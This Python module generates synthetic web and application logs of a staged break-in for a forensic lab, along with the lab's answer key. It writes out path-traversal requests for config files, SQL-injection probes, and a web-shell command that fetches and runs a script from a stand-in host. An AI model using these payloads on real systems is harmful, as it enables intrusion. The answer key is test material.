"""Writes the two log files of a break-in. Every lab gets its own people, addresses and files.

The logs are generated, not recorded, so the answers are known exactly and there is no real
person or machine in them: the IP addresses are from the ranges reserved for documentation.
"""
import base64
import random
from datetime import datetime, timedelta

STAFF = ["james", "emma", "daniel", "sarah", "michael", "laura", "thomas", "anna"]
# The host of the attacker: two of these words, for example "northgate-hosting.example".
HOST_NAMES = ["northgate", "riverside", "silverline", "brightway", "oakfield", "metroline", "eastbay", "highland",
              "clearview", "stonebridge", "lakeshore", "greenfield"]
HOST_KINDS = ["hosting", "downloads", "mirror", "storage", "packages", "updates", "servers", "software"]
TABLES = ["customers", "card_tokens", "home_addresses", "gift_codes", "newsletter", "loyalty_cards"]
CONFIGS = ["config/shop.ini", "config/database.ini", "config/admin.ini", ".env.production", "config/secrets.ini"]
PRODUCTS = ["canvas", "poster", "mug", "calendar", "postcards", "photobook", "magnet", "frame"]
BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/143.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
SCANNED = ["/wp-login.php", "/.git/config", "/phpmyadmin/", "/admin.php", "/backup.zip", "/shell.php", "/.env",
           "/product?id=1'%20OR%201=1--", "/product?id=1%20UNION%20SELECT%20NULL", "/cgi-bin/test", "/server-status"]
LOCAL_OFFSET = timedelta(hours=2)


class Incident:
    def __init__(self, seed: str):
        rng = self.rng = random.Random(seed)
        self.access: list[tuple[datetime, str]] = []
        self.app: list[tuple[datetime, str]] = []
        self.day = datetime(2026, 12, 14)

        addresses = [f"{net}.{host}" for net in ("192.0.2", "198.51.100", "203.0.113") for host in range(5, 250)]
        rng.shuffle(addresses)
        self.attacker, self.second_address, self.scanner, *self.visitors = addresses[:75]
        self.account, self.decoy_account, *self.other_staff = rng.sample(STAFF, 6)
        self.table = rng.choice(TABLES)
        self.config = rng.choice(CONFIGS)
        self.shell = f"thumb_{rng.randrange(16**6):06x}.php"
        self.drop_host = f"{rng.choice(HOST_NAMES)}-{rng.choice(HOST_KINDS)}.example"

        self.everyday_traffic()
        self.loud_scanner()
        self.break_in()

    # ---- writing lines ----

    def hit(self, when, ip, request, status, size, agent, referer="-"):
        stamp = when.strftime("%d/%b/%Y:%H:%M:%S +0000")
        self.access.append((when, f'{ip} - - [{stamp}] "{request} HTTP/1.1" {status} {size} "{referer}" "{agent}"'))

    def note(self, when, text):
        self.app.append((when, f"{(when + LOCAL_OFFSET).strftime('%Y-%m-%d %H:%M:%S')} {text}"))

    def moment(self, start_hour, end_hour):
        return self.day + timedelta(seconds=self.rng.randrange(start_hour * 3600, end_hour * 3600))

    # ---- the story ----

    def everyday_traffic(self):
        rng = self.rng
        for ip in self.visitors:
            agent = rng.choice(BROWSERS)
            for _ in range(rng.randint(1, 3)):
                when = self.moment(0, 24)
                for _ in range(rng.randint(4, 12)):
                    when += timedelta(seconds=rng.randint(2, 70))
                    order = rng.randint(1000, 9999)
                    request, status, size = rng.choice([
                        ("GET /", 200, rng.randint(5000, 5200)),
                        (f"GET /product?name={rng.choice(PRODUCTS)}", 200, rng.randint(3000, 7000)),
                        (f"GET /static/{rng.choice(PRODUCTS)}.jpg", 200, rng.randint(20000, 90000)),
                        ("GET /cart", 200, rng.randint(1500, 2500)),
                        (f"GET /download?file=proof-{order}.pdf", 200, rng.randint(80000, 300000)),
                        (f"GET /download?file=proof-{order}.pdf", 404, 162),
                        ("POST /cart", 302, 0),
                    ])
                    self.hit(when, ip, request, status, size, agent)

        # Staff at work: the same kinds of requests the attacker makes later.
        for name in [*self.other_staff, self.decoy_account, self.account]:
            ip, agent = rng.choice(self.visitors), rng.choice(BROWSERS)
            when = self.moment(7, 14)
            self.staff_login(when, ip, name, agent)
            for _ in range(rng.randint(2, 4)):
                when += timedelta(minutes=rng.randint(2, 25))
                if rng.random() < 0.5:
                    self.export(when, ip, name, "orders", rng.randint(30000, 60000), agent)
                else:
                    self.upload(when, ip, name, f"{rng.choice(PRODUCTS)}_{rng.randint(10, 99)}.jpg", agent)

    def staff_login(self, when, ip, name, agent):
        self.hit(when, ip, "GET /admin/login", 200, 1204, agent)
        when += timedelta(seconds=self.rng.randint(4, 15))
        self.hit(when, ip, "POST /admin/login", 302, 0, agent)
        self.note(when, f"INFO auth: login ok user={name}")
        return when

    def export(self, when, ip, name, table, size, agent):
        self.hit(when, ip, f"GET /admin/export?table={table}", 200, size, agent)
        self.note(when, f"INFO export: table={table} rows={size // 41} user={name}")

    def upload(self, when, ip, name, file, agent):
        self.hit(when, ip, "POST /admin/upload", 302, 0, agent)
        self.note(when, f"INFO upload: saved uploads/{file} user={name}")

    def loud_scanner(self):
        """Noisy and harmless: hundreds of requests, none of which got anything."""
        when = self.moment(4, 5)
        for _ in range(self.rng.randint(260, 340)):
            when += timedelta(seconds=self.rng.choice([0, 0, 1, 1, 2]))
            self.hit(when, self.scanner, f"GET {self.rng.choice(SCANNED)}", self.rng.choice([404, 404, 403]), 162,
                     "sqlmap/1.9 (https://sqlmap.org)")
        for _ in range(12):
            when += timedelta(seconds=2)
            self.hit(when, self.scanner, "POST /admin/login", 401, 1310, "sqlmap/1.9 (https://sqlmap.org)")
            self.note(when, "WARN auth: login failed user=admin")

    def break_in(self):
        rng, agent = self.rng, BROWSERS[0]
        when = self.moment(3, 4)
        for request, size in (("GET /", 5123), ("GET /product?name=canvas", 4410), ("GET /cart", 1822),
                              (f"GET /download?file=proof-{rng.randint(1000, 9999)}.pdf", 120331)):
            self.hit(when, self.attacker, request, 200, size, agent)
            when += timedelta(seconds=rng.randint(9, 60))
        for depth, status in ((1, 404), (3, 404), (2, 200)):
            size = rng.randint(400, 900) if status == 200 else 162
            self.hit(when, self.attacker, f"GET /download?file={'..%2F' * depth}{self.config}", status, size, agent)
            when += timedelta(seconds=rng.randint(12, 50))

        when = self.staff_login(when + timedelta(minutes=rng.randint(3, 9)), self.attacker, self.account, agent)
        # The two files use different clocks. Whoever forgets that finds this innocent login instead.
        innocent = when - LOCAL_OFFSET
        self.hit(innocent, rng.choice(self.visitors), "POST /admin/login", 302, 0, BROWSERS[1])
        self.note(innocent, f"INFO auth: login ok user={self.decoy_account}")

        when += timedelta(seconds=rng.randint(40, 120))
        self.hit(when, self.attacker, f"GET /admin/export?table={self.table}", 200, rng.randint(2_000_000, 6_000_000), agent)
        self.note(when, "ERROR export: audit record could not be written")
        when += timedelta(minutes=rng.randint(2, 6))
        self.hit(when, self.attacker, "POST /admin/upload", 302, 0, agent)
        self.note(when, f"INFO upload: saved uploads/{self.shell} user={self.account}")

        # Hours later, from another address, the file they left behind is put to work.
        when = self.moment(19, 20)
        for command in ("id", "uname -a", "ls -la /var/www/config",
                        f"curl -s http://{self.drop_host}/x.sh -o /tmp/.x && sh /tmp/.x"):
            encoded = base64.b64encode(command.encode()).decode().replace("+", "%2B").replace("/", "%2F").replace("=", "%3D")
            self.hit(when, self.second_address, f"GET /uploads/{self.shell}?c={encoded}", 200, rng.randint(40, 900),
                     "python-requests/2.32.5")
            when += timedelta(seconds=rng.randint(15, 80))

    # ---- what the player gets ----

    def access_log(self) -> str:
        return "\n".join(line for _, line in sorted(self.access, key=lambda e: e[0])) + "\n"

    def app_log(self) -> str:
        lines = [line for _, line in sorted(self.app, key=lambda e: e[0])]
        return "\n".join(["# lantern-prints application log, local time (UTC+02:00)", *lines]) + "\n"

    def answers(self) -> dict[str, list[str]]:
        return {
            "entry": [self.attacker, self.config],
            "loot": [self.account, self.table],
            "backdoor": [self.shell, self.drop_host],
        }
